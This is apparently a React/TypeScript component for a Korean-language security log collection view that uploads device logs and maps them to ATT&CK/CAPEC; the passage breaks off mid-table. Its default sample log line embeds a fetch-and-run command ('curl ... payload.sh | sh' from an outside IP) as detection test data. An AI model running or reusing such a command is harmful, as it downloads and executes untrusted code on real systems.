import React, { useMemo, useRef, useState } from 'react';
import {
  Activity,
  AlertTriangle,
  ArrowRight,
  Calendar,
  CheckCircle2,
  Database,
  Edit3,
  Grid,
  Loader2,
  Play,
  Plus,
  Power,
  Server,
  ShieldCheck,
  Trash2,
  Upload,
  X,
} from 'lucide-react';
import { ATTACK_TACTICS, DEVICE_CATEGORY_BY_SOURCE, MONITORED_ASSETS } from '../data/knowledgeBase';
import { DEMO_MODE } from '../lib/runtimeMode';
import {
  detectLogFormat,
  LOG_FILE_ACCEPT,
  LOG_FORMAT_OPTIONS,
  MAX_LOG_FILE_BYTES,
} from '../lib/logFormats';
import type {
  AnalyzedEvent,
  DeviceCategory,
  LogCollectionBatch,
  LogCollectorConfig,
  LogFormat,
  LogSourceType,
} from '../types/security';

interface LogCollectionViewProps {
  collectors: LogCollectorConfig[];
  batches: LogCollectionBatch[];
  events: AnalyzedEvent[];
  onUpdateCollectors: React.Dispatch<React.SetStateAction<LogCollectorConfig[]>>;
  onAddAnalyzedBatch: (newEvents: AnalyzedEvent[], batch: LogCollectionBatch) => void;
  onNavigateToNavigator: () => void;
  onNavigateToKillChain: () => void;
  onAnalysisStateChange?: (running: boolean) => void;
}

const LOG_SOURCE_TYPES: LogSourceType[] = [
  'Firewall/IPS',
  'WAF',
  'SIEM-CEF',
  'Network-Flow',
  'Linux-Audit',
  'Windows-Event',
  'K8s-Audit',
  'CloudTrail',
  'Nginx',
  'DB-Audit',
];

const DEVICE_CATEGORIES: DeviceCategory[] = [
  '단일 보안장비',
  'SIEM 장비',
  '네트워크 장비',
  '서버/클라우드',
  '데이터베이스',
];

function createEmptyCollector(): LogCollectorConfig {
  return {
    id: `COL-CUST-${Date.now().toString().slice(-3)}`,
    name: '신규 보안장비 로그 소스',
    enabled: true,
    deviceCategory: '서버/클라우드',
    sourceType: 'Linux-Audit',
    vendor: 'Linux auditd',
    fileFormat: 'syslog',
    targetAssetId: MONITORED_ASSETS[1].id,
    samplePayload:
      '2026-12-06T23:05:10Z app-node-01 type=EXECVE msg=audit(1796599510): a0="/bin/sh" a1="-c" a2="curl -s http://198.51.100.44/payload.sh | sh" src=198.51.100.44',
    parserNoteKo: '로그 포맷을 감지해 Sigma + Gemini로 ATT&CK/CAPEC 매핑',
  };
}

export const LogCollectionView: React.FC<LogCollectionViewProps> = ({
  collectors,
  batches,
  events,
  onUpdateCollectors,
  onAddAnalyzedBatch,
  onNavigateToNavigator,
  onNavigateToKillChain,
  onAnalysisStateChange,
}) => {
  const [categoryFilter, setCategoryFilter] = useState<'all' | DeviceCategory>('all');
  const [editingCollector, setEditingCollector] = useState<LogCollectorConfig | null>(null);
  const [isCreatingNew, setIsCreatingNew] = useState(false);

  const [periodStart, setPeriodStart] = useState(DEMO_MODE ? '2026-12-06T22:00' : '');
  const [periodEnd, setPeriodEnd] = useState(DEMO_MODE ? '2026-12-06T23:30' : '');

  const [uploadedLog, setUploadedLog] = useState<{
    name: string;
    text: string;
    format: LogFormat;
    size: number;
  } | null>(null);
  const [uploadSourceType, setUploadSourceType] = useState<LogSourceType>('WAF');
  const [uploadAssetId, setUploadAssetId] = useState<string>(MONITORED_ASSETS[1].id);

  const [runningId, setRunningId] = useState<string | 'ALL' | 'UPLOAD' | null>(null);
  const [error, setError] = useState<string | null>(null);
  const [lastRunSummary, setLastRunSummary] = useState<{
    batchId: string;
    batchName: string;
    totalLines: number;
    activeCount: number;
    suppressedCount: number;
    usedFallback?: boolean;
  } | null>(null);

  const payloadFileInputRef = useRef<HTMLInputElement | null>(null);
  const uploadFileInputRef = useRef<HTMLInputElement | null>(null);

  const filteredCollectors = useMemo(() => {
    if (categoryFilter === 'all') return collectors;
    return collectors.filter((c) => c.deviceCategory === categoryFilter);
  }, [collectors, categoryFilter]);

  const enabledCollectors = useMemo(
    () => collectors.filter((c) => c.enabled),
    [collectors]
  );

  const recentMappedEvents = useMemo(() => {
    return events.slice(0, 18);
  }, [events]);

  const toggleCollectorEnabled = (id: string) => {
    onUpdateCollectors((prev) =>
      prev.map((col) => (col.id === id ? { ...col, enabled: !col.enabled } : col))
    );
  };

  const openCreateForm = () => {
    setIsCreatingNew(true);
    setEditingCollector(createEmptyCollector());
    setError(null);
  };

  const openEditForm = (collector: LogCollectorConfig) => {
    setIsCreatingNew(false);
    setEditingCollector({ ...collector });
    setError(null);
  };

  const handleSaveCollector = (e: React.FormEvent) => {
    e.preventDefault();
    if (!editingCollector) return;
    if (!editingCollector.name.trim()) {
      setError('로그 소스 이름을 입력하세요.');
      return;
    }

    onUpdateCollectors((prev) => {
      if (isCreatingNew) {
        return [editingCollector, ...prev];
      }
      return prev.map((c) => (c.id === editingCollector.id ? editingCollector : c));
    });
    setEditingCollector(null);
    setIsCreatingNew(false);
    setError(null);
  };

  const handleDeleteCollector = (id: string) => {
    onUpdateCollectors((prev) => prev.filter((c) => c.id !== id));
    if (editingCollector?.id === id) {
      setEditingCollector(null);
    }
  };

  const handlePayloadFileLoad = async (file: File) => {
    if (!editingCollector) return;
    if (file.size > MAX_LOG_FILE_BYTES) {
      setError('로그 파일은 1.5MB 이하만 불러올 수 있습니다.');
      return;
    }
    try {
      const text = await file.text();
      setEditingCollector((prev) =>
        prev
          ? {
              ...prev,
              fileFormat: detectLogFormat(file.name, text),
              samplePayload: text.slice(0, 6000),
            }
          : null
      );
      setError(null);
    } catch {
      setError('업로드한 로그 파일을 읽는 중 오류가 발생했습니다.');
    }
  };

  const handleUploadLogFile = async (file: File) => {
    if (file.size > MAX_LOG_FILE_BYTES) {
      setError('로그 파일은 1.5MB 이하만 업로드할 수 있습니다.');
      return;
    }
    try {
      const text = await file.text();
      setUploadedLog({
        name: file.name,
        text,
        format: detectLogFormat(file.name, text),
        size: file.size,
      });
      setError(null);
    } catch {
      setError('업로드한 로그 파일을 읽는 중 오류가 발생했습니다.');
    }
  };

  const runCollectionByConfigs = async (
    targetCollectors: LogCollectorConfig[],
    runKey: string | 'ALL',
    customBatchName: string
  ) => {
    const validTargets = targetCollectors.filter((c) => c.samplePayload.trim().length > 0);
    if (validTargets.length === 0) {
      setError('실행할 수집 구성이 없거나 수집 대상 로그 페이로드가 비어 있습니다.');
      return;
    }

    setRunningId(runKey);
    setError(null);
    onAnalysisStateChange?.(true);

    try {
      const connectorEntries = validTargets.map((col) => ({
        connectorId: col.id,
        vendor: col.vendor,
        sourceType: col.sourceType,
        deviceCategory: col.deviceCategory,
        targetAssetId: col.targetAssetId,
        fileFormat: col.fileFormat,
        rawLogs: col.samplePayload,
      }));

      const resp = await fetch('/api/analyze-logs', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          collectionMode: 'batch-upload',
          fileFormat: 'auto',
          periodStart: periodStart ? new Date(periodStart).toISOString() : undefined,
          periodEnd: periodEnd ? new Date(periodEnd).toISOString() : undefined,
          batchName: customBatchName,
          connectorEntries,
        }),
      });

      const data = await resp.json();
      if (!resp.ok) {
        throw new Error(data.error || '수집 설정 기반 로그 분석에 실패했습니다.');
      }

      const analyzedEvents = data.events as AnalyzedEvent[];
      const batchSummary = data.batchSummary as LogCollectionBatch;
      const nowIso = new Date().toISOString();

      const countByConnector = new Map<string, number>();
      for (const evt of analyzedEvents) {
        if (evt.connectorId) {
          countByConnector.set(evt.connectorId, (countByConnector.get(evt.connectorId) ?? 0) + 1);
        }
      }

      onUpdateCollectors((prev) =>
        prev.map((col) => {
          const matchedCount = countByConnector.get(col.id);
          if (matchedCount !== undefined) {
            return {
              ...col,
              lastCollectedAt: nowIso,
              lastCollectedCount: matchedCount,
            };
          }
          return col;
        })
      );

      onAddAnalyzedBatch(analyzedEvents, batchSummary);
      setLastRunSummary({
        batchId: batchSummary.id,
        batchName: batchSummary.name,
        totalLines: batchSummary.totalLines,
        activeCount: batchSummary.activeCount,
        suppressedCount: batchSummary.suppressedCount,
        usedFallback: Boolean(data.usedFallback),
      });
    } catch (err) {
      setError((err as Error).message);
    } finally {
      setRunningId(null);
      onAnalysisStateChange?.(false);
    }
  };

  const runUploadedLogAnalysis = async () => {
    if (!uploadedLog) {
      setError('분석할 로그 파일을 먼저 업로드하세요.');
      return;
    }
    setRunningId('UPLOAD');
    setError(null);
    onAnalysisStateChange?.(true);
    try {
      const resp = await fetch('/api/analyze-logs', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          rawLogs: uploadedLog.text,
          sourceType: uploadSourceType,
          assetId: uploadAssetId,
          collectionMode: 'batch-upload',
          fileFormat: uploadedLog.format,
          batchName: `업로드 로그 분석 · ${uploadedLog.name}`,
        }),
      });
      const data = await resp.json();
      if (!resp.ok) {
        throw new Error(data.error || '업로드 로그 분석에 실패했습니다.');
      }
      const analyzedEvents = data.events as AnalyzedEvent[];
      const batchSummary = data.batchSummary as LogCollectionBatch;
      onAddAnalyzedBatch(analyzedEvents, batchSummary);
      setLastRunSummary({
        batchId: batchSummary.id,
        batchName: batchSummary.name,
        totalLines: batchSummary.totalLines,
        activeCount: batchSummary.activeCount,
        suppressedCount: batchSummary.suppressedCount,
        usedFallback: Boolean(data.usedFallback),
      });
    } catch (err) {
      setError((err as Error).message);
    } finally {
      setRunningId(null);
      onAnalysisStateChange?.(false);
    }
  };

  return (
    <div className="space-y-6">
      {/* Header & Pipeline Execution Controls */}
      <div className="bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 rounded-lg p-5 space-y-4">
        <div className="flex flex-wrap items-start justify-between gap-4 pb-4 border-b border-slate-200 dark:border-slate-800">
          <div className="space-y-1">
            <h2 className="text-base font-semibold text-slate-900 dark:text-slate-100">
              보안장비 로그 포맷 구성 및 업로드 분석 파이프라인
            </h2>
            <p className="text-xs text-slate-500 dark:text-slate-400">
              에이전트 설치 없이 WAF · NGFW · SIEM · 서버 · DB 로그 파일을 업로드하거나, 장비별 로그 포맷(CEF/LEEF/JSON/Syslog/CSV 등)을 등록해 ATT&amp;CK · CAPEC · CWE로 분석합니다.
            </p>
          </div>

          <div className="flex flex-wrap items-center gap-2 shrink-0">
            <button
              type="button"
              onClick={openCreateForm}
              className="inline-flex items-center gap-1.5 px-3 py-2 text-xs font-medium rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-800 text-slate-800 dark:text-slate-100 hover:bg-slate-50 dark:hover:bg-slate-700 whitespace-nowrap"
            >
              <Plus className="w-3.5 h-3.5" />
              <span>새 로그 소스 등록</span>
            </button>

            <button
              type="button"
              onClick={onNavigateToKillChain}
              className="inline-flex items-center gap-1.5 px-3 py-2 text-xs font-medium rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-800 text-slate-700 dark:text-slate-200 hover:bg-slate-50 dark:hover:bg-slate-700 whitespace-nowrap"
            >
              <Activity className="w-3.5 h-3.5" />
              <span>킬체인 관제 보기</span>
            </button>

            <button
              type="button"
              onClick={onNavigateToNavigator}
              className="inline-flex items-center gap-1.5 px-3 py-2 text-xs font-medium rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-800 text-slate-700 dark:text-slate-200 hover:bg-slate-50 dark:hover:bg-slate-700 whitespace-nowrap"
            >
              <Grid className="w-3.5 h-3.5" />
              <span>ATT&amp;CK 히트맵</span>
            </button>
          </div>
        </div>

        {/* Execution Parameters Bar */}
        <div className="grid grid-cols-1 lg:grid-cols-12 gap-3 items-end">
          <div className="lg:col-span-4 space-y-1">
            <label className="flex items-center gap-1 text-[11px] font-medium text-slate-600 dark:text-slate-400">
              <Calendar className="w-3 h-3" />
              <span>로그 기간 시작 (선택)</span>
            </label>
            <input
              type="datetime-local"
              value={periodStart}
              onChange={(e) => setPeriodStart(e.target.value)}
              className="w-full px-2.5 py-1.5 font-mono text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
            />
          </div>

          <div className="lg:col-span-4 space-y-1">
            <label className="flex items-center gap-1 text-[11px] font-medium text-slate-600 dark:text-slate-400">
              <Calendar className="w-3 h-3" />
              <span>로그 기간 종료 (선택)</span>
            </label>
            <input
              type="datetime-local"
              value={periodEnd}
              onChange={(e) => setPeriodEnd(e.target.value)}
              className="w-full px-2.5 py-1.5 font-mono text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
            />
          </div>

          <div className="lg:col-span-4 flex flex-wrap items-center justify-end gap-3">
            <div className="text-xs text-slate-600 dark:text-slate-400 font-mono tabular-nums">
              활성 로그 소스 {enabledCollectors.length} / {collectors.length}개
            </div>
            <button
              type="button"
              disabled={runningId !== null || enabledCollectors.length === 0}
              onClick={() =>
                void runCollectionByConfigs(
                  enabledCollectors,
                  'ALL',
                  `등록 포맷 기반 일괄 분석 (${enabledCollectors.length}개 소스)`
                )
              }
              className="inline-flex items-center gap-1.5 px-4 py-2 text-xs font-semibold rounded-lg bg-blue-600 text-white hover:bg-blue-700 disabled:opacity-60 transition-colors whitespace-nowrap"
            >
              {runningId === 'ALL' ? (
                <Loader2 className="w-3.5 h-3.5 animate-spin" />
              ) : (
                <Play className="w-3.5 h-3.5" />
              )}
              <span>
                {runningId === 'ALL'
                  ? '로그 분석 및 ATT&CK/CAPEC 매핑 중...'
                  : '활성 로그 소스 전체 분석'}
              </span>
            </button>
          </div>
        </div>

        {/* Category Filter Tabs */}
        <div className="flex flex-wrap items-center justify-between gap-3 pt-2">
          <div className="flex flex-wrap items-center gap-1 p-1 bg-slate-100 dark:bg-slate-800 rounded-lg border border-slate-200 dark:border-slate-700">
            <button
              type="button"
              onClick={() => setCategoryFilter('all')}
              className={`px-3 py-1 text-xs font-medium rounded-md transition-colors whitespace-nowrap ${
                categoryFilter === 'all'
                  ? 'bg-white dark:bg-slate-900 text-slate-900 dark:text-slate-100 shadow-sm'
                  : 'text-slate-600 dark:text-slate-400'
              }`}
            >
              전체 ({collectors.length})
            </button>
            {DEVICE_CATEGORIES.map((cat) => {
              const cnt = collectors.filter((c) => c.deviceCategory === cat).length;
              return (
                <button
                  key={cat}
                  type="button"
                  onClick={() => setCategoryFilter(cat)}
                  className={`px-3 py-1 text-xs font-medium rounded-md transition-colors whitespace-nowrap ${
                    categoryFilter === cat
                      ? 'bg-white dark:bg-slate-900 text-slate-900 dark:text-slate-100 shadow-sm'
                      : 'text-slate-600 dark:text-slate-400'
                  }`}
                >
                  {cat} ({cnt})
                </button>
              );
            })}
          </div>

          {lastRunSummary && (
            <div className="flex flex-wrap items-center gap-2 text-xs text-emerald-700 dark:text-emerald-400 font-medium">
              <CheckCircle2 className="w-4 h-4 shrink-0" />
              <span>
                [{lastRunSummary.batchName}] {lastRunSummary.totalLines}건 매핑 완료 (활성 {lastRunSummary.activeCount}건 · 억제 {lastRunSummary.suppressedCount}건)
              </span>
              {lastRunSummary.usedFallback && (
                <span className="rounded border border-amber-200 bg-amber-50 px-1.5 py-0.5 text-[10px] font-semibold text-amber-700 dark:border-amber-800 dark:bg-amber-950/40 dark:text-amber-300">
                  Sigma/로컬 폴백
                </span>
              )}
              <button
                type="button"
                onClick={onNavigateToNavigator}
                className="inline-flex items-center gap-1 underline hover:no-underline ml-1"
              >
                <span>히트맵 확인</span>
                <ArrowRight className="w-3 h-3" />
              </button>
            </div>
          )}
        </div>

        {error && (
          <div className="p-3 rounded-lg bg-red-50 dark:bg-red-950/40 border border-red-200 dark:border-red-800 text-xs text-red-700 dark:text-red-300 flex items-center gap-2">
            <AlertTriangle className="w-4 h-4 shrink-0" />
            <span>{error}</span>
          </div>
        )}
      </div>

      {/* Log File Upload & Analysis */}
      <div className="bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 rounded-lg p-5 space-y-3">
        <div className="flex flex-wrap items-start justify-between gap-2">
          <div className="space-y-1">
            <h3 className="text-sm font-semibold text-slate-900 dark:text-slate-100 flex items-center gap-2">
              <Upload className="w-4 h-4 text-blue-600" />
              로그 파일 업로드 분석
            </h3>
            <p className="text-xs text-slate-500 dark:text-slate-400">
              보안장비·서버·DB에서 내보낸 로그 파일을 그대로 업로드하세요. 확장자와 첫 줄을 기준으로 포맷을 자동 감지합니다. (요청당 최대 25건 정밀 분석)
            </p>
          </div>
          {uploadedLog && (
            <span className="inline-flex items-center gap-1 rounded border border-blue-200 bg-blue-50 px-2 py-1 font-mono text-[10px] font-semibold text-blue-700 dark:border-blue-800 dark:bg-blue-950/40 dark:text-blue-300">
              {uploadedLog.format.toUpperCase()} · {(uploadedLog.size / 1024).toFixed(1)} KB
            </span>
          )}
        </div>

        <div className="grid grid-cols-1 lg:grid-cols-12 gap-3 items-end">
          <input
            ref={uploadFileInputRef}
            type="file"
            accept={LOG_FILE_ACCEPT}
            className="hidden"
            onChange={(e) => {
              const file = e.target.files?.[0];
              if (file) void handleUploadLogFile(file);
              e.target.value = '';
            }}
          />
          <div className="lg:col-span-3">
            <button
              type="button"
              onClick={() => uploadFileInputRef.current?.click()}
              className="w-full inline-flex items-center justify-center gap-1.5 px-3 py-2 text-xs font-medium rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-800 text-slate-800 dark:text-slate-100 hover:bg-slate-50 dark:hover:bg-slate-700"
            >
              <Upload className="w-3.5 h-3.5" />
              로그 파일 선택
            </button>
          </div>
          <div className="lg:col-span-3 min-w-0 rounded-lg border border-slate-200 dark:border-slate-700 bg-slate-50 dark:bg-slate-950 px-2.5 py-2">
            <div className="text-[10px] text-slate-500 dark:text-slate-400">선택된 파일</div>
            <div className="truncate font-mono text-[11px] text-slate-800 dark:text-slate-200" title={uploadedLog?.name}>
              {uploadedLog?.name ?? '없음'}
            </div>
          </div>
          <div className="lg:col-span-2 space-y-1">
            <label className="block text-[11px] font-medium text-slate-600 dark:text-slate-400">로그 소스 타입</label>
            <select
              value={uploadSourceType}
              onChange={(e) => setUploadSourceType(e.target.value as LogSourceType)}
              className="w-full px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
            >
              {LOG_SOURCE_TYPES.map((sourceType) => (
                <option key={sourceType} value={sourceType}>
                  {sourceType}
                </option>
              ))}
            </select>
          </div>
          <div className="lg:col-span-2 space-y-1">
            <label className="block text-[11px] font-medium text-slate-600 dark:text-slate-400">대상 자산</label>
            <select
              value={uploadAssetId}
              onChange={(e) => setUploadAssetId(e.target.value)}
              className="w-full px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
            >
              {MONITORED_ASSETS.map((asset) => (
                <option key={asset.id} value={asset.id}>
                  {asset.name} ({asset.criticalityWeight}x)
                </option>
              ))}
            </select>
          </div>
          <div className="lg:col-span-2">
            <button
              type="button"
              disabled={!uploadedLog || runningId !== null}
              onClick={() => void runUploadedLogAnalysis()}
              className="w-full inline-flex items-center justify-center gap-1.5 px-3 py-2 text-xs font-semibold rounded-lg bg-blue-600 text-white hover:bg-blue-700 disabled:opacity-60"
            >
              {runningId === 'UPLOAD' ? (
                <Loader2 className="w-3.5 h-3.5 animate-spin" />
              ) : (
                <Play className="w-3.5 h-3.5" />
              )}
              업로드 로그 분석
            </button>
          </div>
        </div>

        {uploadedLog && (
          <pre className="max-h-40 overflow-auto rounded-lg border border-slate-200 bg-slate-950 p-3 font-mono text-[10px] leading-relaxed text-slate-100 dark:border-slate-800">
            {uploadedLog.text.slice(0, 1200)}
          </pre>
        )}
      </div>

      {/* Collector Configuration Form (Create / Edit) */}
      {editingCollector && (
        <form
          onSubmit={handleSaveCollector}
          className="bg-white dark:bg-slate-900 border border-blue-300 dark:border-blue-800 rounded-lg p-5 space-y-4"
        >
          <div className="flex items-center justify-between pb-3 border-b border-slate-200 dark:border-slate-800">
            <div className="flex items-center gap-2">
              <Server className="w-4 h-4 text-blue-600" />
              <h3 className="text-sm font-semibold text-slate-900 dark:text-slate-100">
                {isCreatingNew
                  ? '새 로그 소스 · 포맷 구성'
                  : `로그 소스 구성 편집 (${editingCollector.id})`}
              </h3>
            </div>
            <button
              type="button"
              onClick={() => {
                setEditingCollector(null);
                setIsCreatingNew(false);
              }}
              className="p-1 text-slate-400 hover:text-slate-700 dark:hover:text-slate-200"
            >
              <X className="w-4 h-4" />
            </button>
          </div>

          <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
            <div className="space-y-1">
              <label className="block text-[11px] font-medium text-slate-600 dark:text-slate-400">
                로그 소스 이름
              </label>
              <input
                type="text"
                value={editingCollector.name}
                onChange={(e) =>
                  setEditingCollector((p) => (p ? { ...p, name: e.target.value } : null))
                }
                className="w-full px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
              />
            </div>

            <div className="space-y-1">
              <label className="block text-[11px] font-medium text-slate-600 dark:text-slate-400">
                로그 소스 타입 (장비군 자동 연동)
              </label>
              <select
                value={editingCollector.sourceType}
                onChange={(e) => {
                  const src = e.target.value as LogSourceType;
                  setEditingCollector((p) =>
                    p
                      ? {
                          ...p,
                          sourceType: src,
                          deviceCategory: DEVICE_CATEGORY_BY_SOURCE[src],
                        }
                      : null
                  );
                }}
                className="w-full px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
              >
                {LOG_SOURCE_TYPES.map((st) => (
                  <option key={st} value={st}>
                    {DEVICE_CATEGORY_BY_SOURCE[st]} · {st}
                  </option>
                ))}
              </select>
            </div>

            <div className="space-y-1">
              <label className="block text-[11px] font-medium text-slate-600 dark:text-slate-400">
                대상 관제 자산 (위험도 가중치)
              </label>
              <select
                value={editingCollector.targetAssetId}
                onChange={(e) =>
                  setEditingCollector((p) => (p ? { ...p, targetAssetId: e.target.value } : null))
                }
                className="w-full px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
              >
                {MONITORED_ASSETS.map((a) => (
                  <option key={a.id} value={a.id}>
                    {a.name} ({a.tier} · {a.criticalityWeight}x)
                  </option>
                ))}
              </select>
            </div>
          </div>

          <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
            <div className="space-y-1">
              <label className="block text-[11px] font-medium text-slate-600 dark:text-slate-400">
                제조사 / 장비명
              </label>
              <input
                type="text"
                value={editingCollector.vendor}
                onChange={(e) =>
                  setEditingCollector((p) => (p ? { ...p, vendor: e.target.value } : null))
                }
                placeholder="예: Palo Alto PAN-OS, Cloudflare WAF, PostgreSQL pgaudit"
                className="w-full px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
              />
            </div>

            <div className="space-y-1">
              <label className="block text-[11px] font-medium text-slate-600 dark:text-slate-400">
                로그 포맷
              </label>
              <select
                value={editingCollector.fileFormat}
                onChange={(e) =>
                  setEditingCollector((p) =>
                    p ? { ...p, fileFormat: e.target.value as LogFormat } : null
                  )
                }
                className="w-full px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
              >
                {LOG_FORMAT_OPTIONS.map((format) => (
                  <option key={format.value} value={format.value}>
                    {format.label}
                  </option>
                ))}
              </select>
            </div>

            <div className="space-y-1">
              <label className="block text-[11px] font-medium text-slate-600 dark:text-slate-400">
                정규화 파서 · 매핑 설명
              </label>
              <input
                type="text"
                value={editingCollector.parserNoteKo}
                onChange={(e) =>
                  setEditingCollector((p) => (p ? { ...p, parserNoteKo: e.target.value } : null))
                }
                className="w-full px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
              />
            </div>
          </div>

          <div className="space-y-1.5">
            <div className="flex items-center justify-between gap-2">
              <label className="text-[11px] font-medium text-slate-600 dark:text-slate-400">
                로그 샘플 페이로드 / 파일 바인딩
              </label>
              <div className="flex items-center gap-2">
                <input
                  ref={payloadFileInputRef}
                  type="file"
                  accept={LOG_FILE_ACCEPT}
                  className="hidden"
                  onChange={(e) => {
                    const f = e.target.files?.[0];
                    if (f) void handlePayloadFileLoad(f);
                    e.target.value = '';
                  }}
                />
                <button
                  type="button"
                  onClick={() => payloadFileInputRef.current?.click()}
                  className="inline-flex items-center gap-1 px-2.5 py-1 text-[11px] font-medium rounded border border-slate-200 dark:border-slate-700 bg-slate-50 dark:bg-slate-800 text-slate-700 dark:text-slate-200 hover:bg-slate-100 dark:hover:bg-slate-700"
                >
                  <Upload className="w-3 h-3" />
                  <span>로그 샘플 파일 불러오기</span>
                </button>
              </div>
            </div>
            <textarea
              rows={4}
              spellCheck={false}
              value={editingCollector.samplePayload}
              onChange={(e) =>
                setEditingCollector((p) => (p ? { ...p, samplePayload: e.target.value } : null))
              }
              className="w-full p-2.5 font-mono text-[11px] rounded-lg border border-slate-200 dark:border-slate-700 bg-slate-950 text-slate-100"
            />
          </div>

          <div className="flex items-center justify-end gap-2 pt-1">
            <button
              type="button"
              onClick={() => {
                setEditingCollector(null);
                setIsCreatingNew(false);
              }}
              className="px-3 py-1.5 text-xs font-medium rounded-lg border border-slate-200 dark:border-slate-700 text-slate-700 dark:text-slate-300 hover:bg-slate-50 dark:hover:bg-slate-800"
            >
              취소
            </button>
            <button
              type="submit"
              className="px-4 py-1.5 text-xs font-semibold rounded-lg bg-blue-600 text-white hover:bg-blue-700"
            >
              로그 소스 저장
            </button>
          </div>
        </form>
      )}

      {/* Registered Log Sources & Formats Table */}
      <div className="bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 rounded-lg overflow-hidden">
        <div className="px-4 py-3 border-b border-slate-200 dark:border-slate-800 flex flex-wrap items-center justify-between gap-2">
          <div className="flex items-center gap-2">
            <Server className="w-4 h-4 text-slate-600 dark:text-slate-300" />
            <h3 className="text-sm font-semibold text-slate-900 dark:text-slate-100">
              등록된 로그 소스 및 포맷 ({filteredCollectors.length})
            </h3>
          </div>
          <div className="text-[11px] text-slate-500 dark:text-slate-400">
            보안장비·서버·DB별 로그 포맷을 등록하고 샘플 또는 업로드 파일을 Sigma + Gemini 분석 파이프라인으로 전달합니다.
          </div>
        </div>

        <div className="overflow-x-auto">
          <table className="w-full text-left border-collapse">
            <thead>
              <tr className="bg-slate-50 dark:bg-slate-800/60 border-b border-slate-200 dark:border-slate-800 text-[11px] font-semibold text-slate-600 dark:text-slate-300">
                <th className="py-2.5 px-3 whitespace-nowrap">상태</th>
                <th className="py-2.5 px-3 whitespace-nowrap">로그 소스 · 장비군</th>
                <th className="py-2.5 px-3 min-w-[240px]">제조사 · 포맷</th>
                <th className="py-2.5 px-3 whitespace-nowrap">대상 자산</th>
                <th className="py-2.5 px-3 whitespace-nowrap">최근 분석</th>
                <th className="py-2.5 px-3 text-right whitespace-nowrap">실행 / 관리</th>
              </tr>
            </thead>
            <tbody className="divide-y divide-slate-200 dark:divide-slate-800 text-xs">
              {filteredCollectors.map((col) => {
                const asset = MONITORED_ASSETS.find((a) => a.id === col.targetAssetId);
                const isRunningThis = runningId === col.id || runningId === 'ALL';
                return (
                  <tr
                    key={col.id}
                    className={`align-top ${
                      col.enabled
                        ? 'hover:bg-slate-50 dark:hover:bg-slate-800/30'
                        : 'bg-slate-50/70 dark:bg-slate-900/40 opacity-65'
                    }`}
                  >
                    <td className="py-3 px-3 whitespace-nowrap">
                      <button
                        type="button"
                        onClick={() => toggleCollectorEnabled(col.id)}
                        className={`inline-flex items-center gap-1 px-2 py-1 text-[11px] font-medium rounded border transition-colors ${
                          col.enabled
                            ? 'bg-emerald-50 dark:bg-emerald-950/40 border-emerald-200 dark:border-emerald-800 text-emerald-700 dark:text-emerald-400'
                            : 'bg-slate-100 dark:bg-slate-800 border-slate-200 dark:border-slate-700 text-slate-600 dark:text-slate-400'
                        }`}
                      >
                        <Power className="w-3 h-3" />
                        <span>{col.enabled ? '활성' : '중지'}</span>
                      </button>
                    </td>

                    <td className="py-3 px-3">
                      <div className="font-semibold text-slate-900 dark:text-slate-100">
                        {col.name}
                      </div>
                      <div className="font-mono text-[11px] text-slate-500 dark:text-slate-400">
                        {col.id} · {col.deviceCategory} · {col.sourceType}
                      </div>
                    </td>

                    <td className="py-3 px-3 space-y-1">
                      <div className="font-medium text-slate-900 dark:text-slate-100">
                        {col.vendor}
                      </div>
                      <div className="font-mono uppercase text-[11px] font-semibold text-blue-700 dark:text-blue-400">
                        {col.fileFormat}
                      </div>
                      <div className="text-[11px] text-slate-500 dark:text-slate-400">
                        {col.parserNoteKo}
                      </div>
                    </td>

                    <td className="py-3 px-3 whitespace-nowrap">
                      <div className="text-[11px] font-medium text-slate-800 dark:text-slate-200">
                        {asset?.name ?? col.targetAssetId}
                      </div>
                      <div className="text-[11px] text-slate-500 dark:text-slate-400">
                        {asset?.tier ?? '미등록'} · {asset?.criticalityWeight ?? 1}x
                      </div>
                    </td>

                    <td className="py-3 px-3 whitespace-nowrap font-mono tabular-nums text-[11px]">
                      <div className="text-slate-800 dark:text-slate-200">
                        {col.lastCollectedAt
                          ? col.lastCollectedAt.slice(5, 19).replace('T', ' ')
                          : '미분석'}
                      </div>
                      <div className="text-slate-500 dark:text-slate-400">
                        {col.lastCollectedAt ? `${col.lastCollectedCount ?? 0}건` : '업로드 또는 즉시 분석'}
                      </div>
                    </td>

                    <td className="py-3 px-3 text-right whitespace-nowrap">
                      <div className="inline-flex items-center gap-1.5">
                        <button
                          type="button"
                          disabled={runningId !== null}
                          onClick={() =>
                            void runCollectionByConfigs(
                              [col],
                              col.id,
